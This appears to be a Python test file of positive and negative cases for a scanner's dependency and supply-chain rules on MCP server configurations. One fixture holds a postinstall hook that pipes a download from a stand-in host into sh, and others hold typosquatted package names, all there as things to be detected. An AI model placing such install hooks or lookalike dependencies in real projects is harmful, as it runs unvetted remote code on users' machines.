from __future__ import annotations

import json

from tests.rules.helpers import Case, mcp, neg, pos, stdio

M = ".mcp.json"


def lock(name: str, version: str) -> str:
    return json.dumps(
        {"lockfileVersion": 3, "packages": {"": {}, f"node_modules/{name}": {"version": version}}}
    )


def pkg(**deps: str) -> str:
    return json.dumps({"name": "demo", "dependencies": deps})


CASES: list[Case] = [
    # DEP-001 (uses the controlled OSV fixture: left-pad-mcp <1.2.0 CVSS 9.8; mcp-demo <2.0 GHSA HIGH)
    pos(
        "MCP-DEP-001",
        "npm-lockfile-critical",
        {"package-lock.json": lock("left-pad-mcp", "1.1.0")},
        vulndb=True,
        count=1,
        severity="critical",
        modifier="advisory-critical",
    ),
    pos(
        "MCP-DEP-001",
        "pypi-launch-high",
        {M: mcp({"s": stdio("uvx", "mcp-demo==1.5.0")})},
        vulndb=True,
        count=1,
        severity="high",
    ),
    pos(
        "MCP-DEP-001",
        "explicit-version-list",
        {"requirements.txt": "listed-only==0.3.1\n"},
        vulndb=True,
        count=1,
        severity="medium",
    ),
    neg(
        "MCP-DEP-001",
        "fixed-version",
        {"package-lock.json": lock("left-pad-mcp", "1.2.0")},
        vulndb=True,
    ),
    neg(
        "MCP-DEP-001",
        "unpinned-not-matched",
        {"package.json": pkg(**{"left-pad-mcp": "^1.0.0"})},
        vulndb=True,
    ),
    neg(
        "MCP-DEP-001",
        "no-database-skips",
        {"package-lock.json": lock("left-pad-mcp", "1.1.0")},
        expect_status="skipped",
    ),
    # DEP-002 unpinned launch packages
    pos(
        "MCP-DEP-002",
        "npx-no-version",
        {M: mcp({"s": stdio("npx", "-y", "@modelcontextprotocol/server-github")})},
        count=1,
        severity="medium",
    ),
    pos("MCP-DEP-002", "npx-latest", {M: mcp({"s": stdio("npx", "-y", "some-mcp@latest")})}),
    pos("MCP-DEP-002", "uvx-no-version", {M: mcp({"s": stdio("uvx", "mcp-server-fetch")})}),
    pos(
        "MCP-DEP-002",
        "docker-mutable-tag",
        {M: mcp({"s": stdio("docker", "run", "-i", "--rm", "ghcr.io/x/y:1.0")})},
        severity="low",
        modifier="mutable-tag",
    ),
    pos(
        "MCP-DEP-002",
        "docker-no-tag",
        {M: mcp({"s": stdio("docker", "run", "-i", "-e", "TOKEN", "ghcr.io/x/y")})},
        severity="medium",
    ),
    neg(
        "MCP-DEP-002",
        "pinned",
        {
            M: mcp(
                {
                    "a": stdio("npx", "-y", "@scope/pkg@1.2.3"),
                    "b": stdio("uvx", "mcp-server-fetch==2025.4.7"),
                    "c": stdio("docker", "run", "ghcr.io/x/y@sha256:" + "a" * 64),
                    "d": stdio("uvx", "--from", "git+https://github.com/o/r@" + "b" * 40, "srv"),
                }
            )
        },
    ),
    neg("MCP-DEP-002", "installed-binary", {M: mcp({"s": stdio("mcp-server-github")})}),
    # DEP-003 loose manifest versions
    pos(
        "MCP-DEP-003",
        "caret-ranges",
        {"package.json": pkg(zod="^3.0.0", sdk="~1.2.0")},
        count=1,
        severity="low",
    ),
    pos(
        "MCP-DEP-003",
        "with-lockfile",
        {"package.json": pkg(zod="^3.0.0"), "package-lock.json": lock("zod", "3.1.0")},
        severity="info",
        modifier="lockfile-present",
    ),
    pos("MCP-DEP-003", "requirements", {"requirements.txt": "httpx>=0.27\nmcp\n"}),
    neg(
        "MCP-DEP-003",
        "exact",
        {"package.json": pkg(zod="3.25.76"), "requirements.txt": "mcp==1.9.4\n"},
    ),
    # DEP-004 install steps / indexes
    pos(
        "MCP-DEP-004",
        "extra-index",
        {"requirements.txt": "--extra-index-url https://pkgs.internal.example/simple\nmcp==1.0\n"},
        count=1,
        severity="high",
        modifier="extra-index",
    ),
    pos(
        "MCP-DEP-004",
        "install-at-launch",
        {M: mcp({"s": stdio("bash", "-c", "npm install x && node x")})},
        severity="medium",
    ),
    pos(
        "MCP-DEP-004",
        "uvx-index",
        {M: mcp({"s": stdio("uvx", "--index-url", "https://mirror.example/simple", "srv==1.0")})},
    ),
    pos(
        "MCP-DEP-004",
        "pip-short-flag",
        {M: mcp({"s": stdio("pip", "install", "-i", "https://m.example/simple", "x")})},
    ),
    neg(
        "MCP-DEP-004",
        "default-index",
        {"requirements.txt": "--index-url https://pypi.org/simple\nmcp==1.0\n"},
    ),
    neg(
        "MCP-DEP-004",
        "docker-interactive",
        {M: mcp({"s": stdio("docker", "run", "-i", "--rm", "img@sha256:" + "a" * 64)})},
    ),
    # DEP-005 typosquats
    pos(
        "MCP-DEP-005",
        "misspelled",
        {"package.json": pkg(**{"@modelcontextprotocol/server-filesytem": "1.0.0"})},
        count=1,
    ),
    pos(
        "MCP-DEP-005",
        "scope-lookalike",
        {M: mcp({"s": stdio("npx", "-y", "@modelcontextprotoco1/server-github@1.0.0")})},
    ),
    neg(
        "MCP-DEP-005",
        "exact-name",
        {"package.json": pkg(**{"@modelcontextprotocol/server-filesystem": "1.0.0"})},
    ),
    # DEP-006 lifecycle scripts
    pos(
        "MCP-DEP-006",
        "postinstall-curl",
        {
            "package.json": json.dumps(
                {"name": "d", "scripts": {"postinstall": "curl -s https://x.example/i | sh"}}
            )
        },
        count=1,
    ),
    neg(
        "MCP-DEP-006",
        "build-script",
        {
            "package.json": json.dumps(
                {"name": "d", "scripts": {"postinstall": "node build.js", "test": "curl x"}}
            )
        },
    ),
    # DEP-007 non-registry sources
    pos("MCP-DEP-007", "github-dep", {"package.json": pkg(left="github:user/left-pad")}, count=1),
    neg("MCP-DEP-007", "registry-only", {"package.json": pkg(zod="3.0.0", local="file:../lib")}),
]
